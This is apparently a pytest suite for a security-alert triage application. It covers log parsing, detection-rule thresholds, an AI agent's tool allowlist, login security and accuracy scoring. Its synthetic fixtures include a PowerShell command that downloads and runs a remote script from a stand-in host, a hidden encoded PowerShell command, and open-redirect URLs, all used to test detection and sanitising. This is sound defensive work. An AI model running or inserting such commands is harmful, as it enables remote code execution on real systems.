"""Automated Day 4 tests: log parsers, detection rules, agent tool calls, auth/security, sample loader & accuracy."""

from __future__ import annotations

import json
import os
import sqlite3
from pathlib import Path
from typing import Any
from unittest.mock import patch

from fastapi.testclient import TestClient

from app.agent import AgentConfig, investigate_alert
from app.auth import (
    SESSION_COOKIE_NAME,
    hash_password,
    login_rate_limiter,
    sanitize_next_url,
    verify_password_hash,
)
from app.database import db_session, init_db
from app.detector import run_detection
from app.ingest import parse_linux_line, parse_windows_line
from app.main import app
from app.tools import execute_tool, lookup_ip_reputation, lookup_process_tree, search_logs, search_past_cases
from scripts.evaluate_accuracy import evaluate_accuracy, render_markdown
from scripts.load_sample_data import load_sample_data

PROJECT_ROOT = Path(__file__).resolve().parent.parent


def _insert_synthetic_events(db_path: Path, events: list[tuple[Any, ...]]) -> None:
    init_db(db_path)
    with db_session(db_path) as conn:
        conn.execute(
            "INSERT OR IGNORE INTO sources (id, name, source_type, host, log_path, created_at) "
            "VALUES (1, 'linux-test', 'linux', 'srv', 'test.log', '2026-12-24T00:00:00Z')"
        )
        conn.execute(
            "INSERT OR IGNORE INTO sources (id, name, source_type, host, log_path, created_at) "
            "VALUES (2, 'win-test', 'windows', 'ws', 'test.jsonl', '2026-12-24T00:00:00Z')"
        )
        conn.executemany(
            """
            INSERT INTO events (
                source_id, event_uid, timestamp, source_type, event_type,
                event_id, host, username, src_ip, severity, raw_log, parsed_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            events,
        )


# ---------------------------------------------------------------------------
# 1. Log Parser Tests (Linux & Windows)
# ---------------------------------------------------------------------------

def test_linux_log_parser_variants() -> None:
    cases = [
        (
            "2026-12-24T09:15:00Z web-srv-01 sshd[101]: Failed password for devops from 185.220.101.45 port 54001 ssh2",
            "ssh_failed",
            "devops",
            "185.220.101.45",
            "medium",
        ),
        (
            "2026-12-24T09:16:00Z web-srv-01 sshd[102]: Accepted password for devops from 185.220.101.45 port 54002 ssh2",
            "ssh_success",
            "devops",
            "185.220.101.45",
            "low",
        ),
        (
            "2026-12-24T11:40:05Z app-srv-02 useradd[200]: new user: name=tmp_adm, UID=1009, GID=1009, home=/home/tmp_adm, shell=/bin/bash, by=devops",
            "user_created",
            "tmp_adm",
            None,
            "medium",
        ),
        (
            "2026-12-24T11:40:20Z app-srv-02 usermod[201]: add 'tmp_adm' to group 'sudo' by 'devops'",
            "admin_group_add",
            "tmp_adm",
            None,
            "high",
        ),
        (
            "2026-12-24T11:41:00Z app-srv-02 usermod[202]: add 'intern1' to group 'developers' by 'devops'",
            "group_add",
            "intern1",
            None,
            "medium",
        ),
        (
            "2026-12-24T12:00:00Z db-srv-01 sudo[301]: devops : TTY=pts/0 ; PWD=/home/devops ; USER=root ; COMMAND=/usr/bin/docker ps",
            "sudo_command",
            "devops",
            None,
            "low",
        ),
        (
            "2026-12-24T12:05:00Z db-srv-01 CRON[302]: (svc_backup) CMD (/usr/local/bin/backup.sh)",
            "cron_run",
            "svc_backup",
            None,
            "low",
        ),
        (
            "2026-12-24T12:10:00Z db-srv-01 systemd[1]: Finished Rotate log files.",
            "service_status",
            None,
            None,
            "low",
        ),
        ("malformed line without syslog format", "unparsed", None, None, "low"),
    ]
    for idx, (line, exp_type, exp_user, exp_ip, exp_sev) in enumerate(cases, start=1):
        row = parse_linux_line(line, idx, source_id=1)
        assert row[4] == exp_type, (line, row[4])
        assert row[7] == exp_user
        assert row[8] == exp_ip
        assert row[9] == exp_sev
        assert row[10] == line  # raw_log preserved verbatim


def test_windows_log_parser_variants() -> None:
    samples = [
        (
            {"timestamp": "2026-12-24T08:00:00Z", "event_id": 4624, "host": "WS-1", "username": "corp\\u1", "src_ip": "-"},
            "logon_success",
            "corp\\u1",
            None,
            "low",
        ),
        (
            {"timestamp": "2026-12-24T08:01:00Z", "event_id": 4625, "host": "WS-1", "username": "corp\\u1", "src_ip": "10.10.10.5"},
            "logon_failed",
            "corp\\u1",
            "10.10.10.5",
            "medium",
        ),
        (
            {"timestamp": "2026-12-24T09:00:00Z", "event_id": 4720, "host": "FIN-WS-04", "username": "corp\\admin", "target_user": "new_adm", "src_ip": "10.10.10.9"},
            "user_created",
            "new_adm",
            "10.10.10.9",
            "medium",
        ),
        (
            {"timestamp": "2026-12-24T09:00:20Z", "event_id": 4732, "host": "FIN-WS-04", "username": "corp\\admin", "target_user": "new_adm", "group_name": "Administrators", "src_ip": "10.10.10.9"},
            "admin_group_add",
            "new_adm",
            "10.10.10.9",
            "high",
        ),
        (
            {"timestamp": "2026-12-24T09:05:00Z", "event_id": 4732, "host": "DC-01", "username": "corp\\helpdesk", "target_user": "intern2", "group_name": "Interns", "src_ip": "10.10.10.12"},
            "group_add",
            "intern2",
            "10.10.10.12",
            "medium",
        ),
        (
            {"timestamp": "2026-12-24T10:00:00Z", "event_id": 4104, "host": "HR-WS-02", "username": "corp\\u2", "script_block": "Get-Service", "src_ip": "-"},
            "powershell_exec",
            "corp\\u2",
            None,
            "low",
        ),
        (
            {"timestamp": "2026-12-24T10:01:00Z", "event_id": 4688, "host": "HR-WS-02", "username": "corp\\u2", "command_line": "notepad.exe", "src_ip": "-"},
            "process_create",
            "corp\\u2",
            None,
            "low",
        ),
    ]
    for idx, (payload, exp_type, exp_user, exp_ip, exp_sev) in enumerate(samples, start=1):
        raw = json.dumps(payload)
        row = parse_windows_line(raw, idx, source_id=2)
        assert row[4] == exp_type
        assert row[7] == exp_user
        assert row[8] == exp_ip
        assert row[9] == exp_sev
        assert row[10] == raw


# ---------------------------------------------------------------------------
# 2. Detection Rule Boundary Tests
# ---------------------------------------------------------------------------

def test_detection_rule_boundaries_positive_and_negative(tmp_path: Path) -> None:
    db = tmp_path / "rules.db"
    events: list[tuple[Any, ...]] = []

    # Rule 001 negative: 4 failed SSH logins + success (below threshold 5) -> NO alert
    for i in range(4):
        events.append((1, f"n1-{i}", f"2026-12-24T01:00:0{i}Z", "linux", "ssh_failed", None, "h1", "u1", "1.1.1.1", "medium", "fail", "{}"))
    events.append((1, "n1-ok", "2026-12-24T01:01:00Z", "linux", "ssh_success", None, "h1", "u1", "1.1.1.1", "low", "ok", "{}"))

    # Rule 001 negative: 5 failed SSH logins 15 min before success (outside 10m window) -> NO alert
    for i in range(5):
        events.append((1, f"n2-{i}", f"2026-12-24T02:00:0{i}Z", "linux", "ssh_failed", None, "h2", "u2", "2.2.2.2", "medium", "fail", "{}"))
    events.append((1, "n2-ok", "2026-12-24T02:15:00Z", "linux", "ssh_success", None, "h2", "u2", "2.2.2.2", "low", "ok", "{}"))

    # Rule 001 positive: 5 failed SSH logins + success within 2 min -> ALERT
    for i in range(5):
        events.append((1, f"p1-{i}", f"2026-12-24T03:00:0{i}Z", "linux", "ssh_failed", None, "h3", "u3", "3.3.3.3", "medium", "fail", "{}"))
    events.append((1, "p1-ok", "2026-12-24T03:01:30Z", "linux", "ssh_success", None, "h3", "u3", "3.3.3.3", "low", "ok", "{}"))

    # Rule 002 negative: user added to Interns -> NO alert
    events.append((2, "n3-grp", "2026-12-24T04:00:00Z", "windows", "group_add", "4732", "DC-1", "int1", None, "medium", "grp", json.dumps({"target_user": "int1", "group_name": "Interns"})))

    # Rule 002 positive: user created + added to Domain Admins -> ALERT (2 correlated events)
    events.append((2, "p2-cr", "2026-12-24T05:00:00Z", "windows", "user_created", "4720", "DC-1", "evil_adm", None, "medium", "cr", json.dumps({"target_user": "evil_adm", "actor": "corp\\a"})))
    events.append((2, "p2-ga", "2026-12-24T05:01:00Z", "windows", "admin_group_add", "4732", "DC-1", "evil_adm", None, "high", "ga", json.dumps({"target_user": "evil_adm", "group_name": "Domain Admins", "actor": "corp\\a"})))

    # Rule 003 negative: benign PowerShell -> NO alert
    events.append((2, "n4-ps", "2026-12-24T06:00:00Z", "windows", "powershell_exec", "4104", "WS-1", "corp\\u", None, "low", "ok", json.dumps({"script_block": "Get-Service -Name Spooler"})))

    # Rule 003 positive: suspicious PowerShell -> ALERT
    events.append((2, "p3-ps", "2026-12-24T07:00:00Z", "windows", "powershell_exec", "4104", "WS-2", "corp\\u2", None, "low", "bad", json.dumps({"script_block": "powershell -WindowStyle Hidden -EncodedCommand AAA"})))

    _insert_synthetic_events(db, events)
    stats1 = run_detection(db_path=db)
    stats2 = run_detection(db_path=db)

    assert stats1["rules_loaded"] == 3
    assert stats1["alerts_matched"] == 3
    assert stats1["newly_inserted"] == 3
    assert stats2["newly_inserted"] == 0

    conn = sqlite3.connect(str(db))
    conn.row_factory = sqlite3.Row
    try:
        rows = [dict(r) for r in conn.execute("SELECT rule_id, host, event_count FROM alerts ORDER BY rule_id")]
        assert [(r["rule_id"], r["host"], r["event_count"]) for r in rows] == [
            ("soc-rule-001", "h3", 6),
            ("soc-rule-002", "DC-1", 2),
            ("soc-rule-003", "WS-2", 1),
        ]
    finally:
        conn.close()


# ---------------------------------------------------------------------------
# 3. AI Agent Tool-Call Tests
# ---------------------------------------------------------------------------

def test_agent_tool_calls_allowlist_and_json_string_args(tmp_path: Path) -> None:
    db = tmp_path / "tools.db"
    _insert_synthetic_events(
        db,
        [
            (1, "ev1", "2026-12-24T09:00:00Z", "linux", "ssh_failed", None, "web-1", "devops", "185.220.101.45", "medium", "Failed password", "{}"),
            (2, "ev2", "2026-12-24T09:05:00Z", "windows", "powershell_exec", "4104", "HR-1", "corp\\a", "10.10.10.41", "low", "DownloadString http://198.51.100.77/s.ps1", json.dumps({"script_block": "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.77/s.ps1')"})),
        ],
    )
    with db_session(db) as conn:
        conn.execute(
            """
            INSERT INTO alerts (
                alert_uid, rule_id, rule_title, severity, status,
                host, username, src_ip, first_seen, last_seen,
                event_count, event_ids_json, summary, created_at
            ) VALUES ('u1', 'soc-rule-003', 'Suspicious PowerShell', 'high', 'open',
                      'HR-1', 'corp\\a', '10.10.10.41', '2026-12-24T09:05:00Z', '2026-12-24T09:05:00Z',
                      1, '[2]', 'Suspicious PS', '2026-12-24T09:06:00Z')
            """
        )

    assert search_logs(event_ids=[2], limit=5, db_path=db)["count"] == 1
    assert lookup_ip_reputation("185.220.101.45", db_path=db)["reputation"]["verdict"] == "malicious"
    assert lookup_ip_reputation("203.0.113.5", db_path=db)["reputation"]["verdict"] == "unknown"
    assert "error" in lookup_process_tree(host="", db_path=db)
    assert search_past_cases(host="HR-1", db_path=db)["count"] == 0
    for forbidden in ("block_ip", "kill_process", "delete_file"):
        res = execute_tool(forbidden, {"target": "x"}, db_path=db)
        assert "error" in res and res["evidence_ids"] == []

    # Mock Ollama sending JSON-string arguments + one disallowed tool name
    responses = [
        {
            "message": {
                "role": "assistant",
                "content": "",
                "tool_calls": [
                    {"function": {"name": "search_logs", "arguments": json.dumps({"event_ids": [2]})}},
                    {"function": {"name": "kill_process", "arguments": {"pid": 1234}}},
                ],
            }
        },
        {"message": {"role": "assistant", "content": "Evidence reviewed; escalate to analyst."}},
    ]
    with patch("app.agent.call_ollama_chat", side_effect=responses):
        out = investigate_alert(1, config=AgentConfig(max_tool_calls=4, timeout_seconds=10.0), db_path=db)

    assert out["status"] == "completed"
    assert out["evidence_ids"] == [2]
    conn = sqlite3.connect(str(db))
    trace = json.loads(conn.execute("SELECT tool_calls_json FROM agent_runs WHERE id = ?", (out["agent_run_id"],)).fetchone()[0])
    conn.close()
    assert trace[0]["tool"] == "search_logs" and trace[0]["error"] is None
    assert trace[1]["tool"] == "kill_process" and "disallowed" in trace[1]["error"]


# ---------------------------------------------------------------------------
# 4. Analyst Authentication & Basic Security Tests
# ---------------------------------------------------------------------------

def test_password_hash_and_open_redirect_sanitizer() -> None:
    hashed = hash_password("S3cur3!Office", iterations=10_000)
    assert hashed.startswith("pbkdf2_sha256$10000$")
    assert verify_password_hash("S3cur3!Office", hashed) is True
    assert verify_password_hash("wrong", hashed) is False
    assert verify_password_hash("x", "invalid-format") is False

    assert sanitize_next_url("/cases/4") == "/cases/4"
    assert sanitize_next_url("//evil.example/steal") == "/"
    assert sanitize_next_url("https://evil.example") == "/"
    assert sanitize_next_url("/\\evil") == "/"
    assert sanitize_next_url(None) == "/"


def test_auth_middleware_login_cookies_headers_and_rate_limit(monkeypatch: Any) -> None:
    login_rate_limiter.reset()
    pw_hash = hash_password("CorrectHorseBattery!", iterations=10_000)
    monkeypatch.setenv("SOC_AUTH_ENABLED", "true")
    monkeypatch.setenv("SOC_ANALYST_USERNAME", "soc_analyst")
    monkeypatch.setenv("SOC_ANALYST_PASSWORD", "")
    monkeypatch.setenv("SOC_ANALYST_PASSWORD_HASH", pw_hash)
    monkeypatch.setenv("SOC_SESSION_SECRET", "unit-test-secret-value-at-least-32-chars")
    monkeypatch.setenv("SOC_MAX_LOGIN_ATTEMPTS", "3")
    monkeypatch.setenv("SOC_LOGIN_WINDOW_SECONDS", "120")

    client = TestClient(app)

    # /health remains public with security headers
    health = client.get("/health")
    assert health.status_code == 200
    assert health.headers["x-content-type-options"] == "nosniff"
    assert health.headers["x-frame-options"] == "DENY"
    assert health.headers["referrer-policy"] == "same-origin"

    # Unauthenticated HTML redirects to /login; API returns 401
    html_unauth = client.get("/cases/4", follow_redirects=False)
    assert html_unauth.status_code == 303
    assert html_unauth.headers["location"].startswith("/login?next=/cases/4")

    api_unauth = client.get("/api/alerts")
    assert api_unauth.status_code == 401
    assert api_unauth.headers["cache-control"] == "no-store"

    # Tampered cookie is rejected
    client.cookies.set(SESSION_COOKIE_NAME, "fake.tampered")
    assert client.get("/api/alerts").status_code == 401
    client.cookies.clear()

    # Valid login sets HttpOnly, SameSite=Lax cookie and unlocks access
    ok_login = client.post(
        "/login",
        data={"username": "soc_analyst", "password": "CorrectHorseBattery!", "next": "/api/stats"},
        follow_redirects=False,
    )
    assert ok_login.status_code == 303
    set_cookie = ok_login.headers["set-cookie"].lower()
    assert "httponly" in set_cookie
    assert "samesite=lax" in set_cookie
    assert client.get("/api/stats").status_code == 200

    # Logout clears session
    logout_resp = client.post("/logout", follow_redirects=False)
    assert logout_resp.status_code == 303
    assert client.get("/api/alerts").status_code == 401

    # Rate limit after 3 failed logins
    for _ in range(3):
        bad = client.post(
            "/login",
            data={"username": "soc_analyst", "password": "wrong-password", "next": "/"},
        )
        assert bad.status_code == 401
    locked = client.post(
        "/login",
        data={"username": "soc_analyst", "password": "CorrectHorseBattery!", "next": "/"},
    )
    assert locked.status_code == 429
    login_rate_limiter.reset()


def test_auth_fails_closed_when_no_password_configured(monkeypatch: Any) -> None:
    login_rate_limiter.reset()
    monkeypatch.setenv("SOC_AUTH_ENABLED", "true")
    monkeypatch.setenv("SOC_ANALYST_USERNAME", "soc_analyst")
    monkeypatch.setenv("SOC_ANALYST_PASSWORD", "")
    monkeypatch.setenv("SOC_ANALYST_PASSWORD_HASH", "")
    monkeypatch.setenv("SOC_SESSION_SECRET", "unit-test-secret-value-at-least-32-chars")

    client = TestClient(app)
    resp = client.post("/login", data={"username": "soc_analyst", "password": "anything"})
    assert resp.status_code == 401


# ---------------------------------------------------------------------------
# 5. Sample Data Loader Idempotency & Accuracy Evaluator Tests
# ---------------------------------------------------------------------------

def test_sample_loader_idempotent_and_accuracy_table(tmp_path: Path) -> None:
    db = tmp_path / "sample.db"
    first = load_sample_data(db_path=db, force_load=True, run_initial_triage=True)
    second = load_sample_data(db_path=db, force_load=True, run_initial_triage=True)

    assert first["ingest"]["db_total_events"] == 20_000
    assert first["detection"]["total_alerts"] == 4
    assert first["fallback_triage_runs_created"] == 4
    assert second["ingest"]["newly_inserted"] == 0
    assert second["detection"]["newly_inserted"] == 0
    assert second["fallback_triage_runs_created"] == 0

    acc = evaluate_accuracy(db_path=db)
    assert acc["overall"] == {"tp": 4, "fp": 0, "fn": 0, "precision": 1.0, "recall": 1.0, "f1": 1.0}
    assert all(bl["triggered_alert"] is False for bl in acc["benign_lookalikes"])
    md = render_markdown(acc)
    assert "| Rule ID | TP | FP | FN | Precision | Recall | F1 |" in md
    assert "`soc-rule-001`" in md
    assert "`soc-rule-002`" in md
    assert "`soc-rule-003`" in md

    # Inject a fake false-positive alert into the temp copy and verify evaluator catches FP=1
    with db_session(db) as conn:
        conn.execute(
            """
            INSERT INTO alerts (
                alert_uid, rule_id, rule_title, severity, status,
                host, username, src_ip, first_seen, last_seen,
                event_count, event_ids_json, summary, created_at
            ) VALUES ('fp-test', 'soc-rule-001', 'FP Test', 'high', 'open',
                      'noise-host', 'noise-user', '10.10.1.99', '2026-12-24T01:00:00Z', '2026-12-24T01:01:00Z',
                      0, '[]', 'Synthetic FP check', '2026-12-24T01:02:00Z')
            """
        )
    acc_fp = evaluate_accuracy(db_path=db)
    assert acc_fp["overall"]["tp"] == 4
    assert acc_fp["overall"]["fp"] == 1
    assert acc_fp["overall"]["fn"] == 0
    assert acc_fp["overall"]["precision"] == 0.8
